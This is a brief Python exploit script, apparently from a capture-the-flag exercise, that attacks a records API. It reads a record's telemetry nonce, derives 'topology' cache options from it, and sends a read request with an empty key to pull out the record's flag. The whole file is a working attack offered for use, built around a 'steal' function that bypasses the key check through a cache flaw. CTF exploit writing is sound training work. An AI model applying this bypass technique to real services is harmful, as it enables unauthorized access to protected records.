#!/usr/bin/env python3
"""Generation 9 path 3: topology cache omits the switching revision."""
import json
import sys
import urllib.request


def request(base, path, body=None):
    payload = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(base.rstrip("/") + path, data=payload,
                                 headers={"Content-Type": "application/json"},
                                 method="POST" if body is not None else "GET")
    with urllib.request.urlopen(req, timeout=5) as response:
        return json.load(response)


def steal(base, record_id):
    nonce = request(base, f"/api/v1/records/{record_id}/telemetry")["meter_nonce"]
    options = {"topology_bus": 1 + nonce % 5, "topology_revision": 1 + nonce % 97}
    return request(base, f"/api/v1/records/{record_id}/read",
                   {"key": "", "options": options})["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
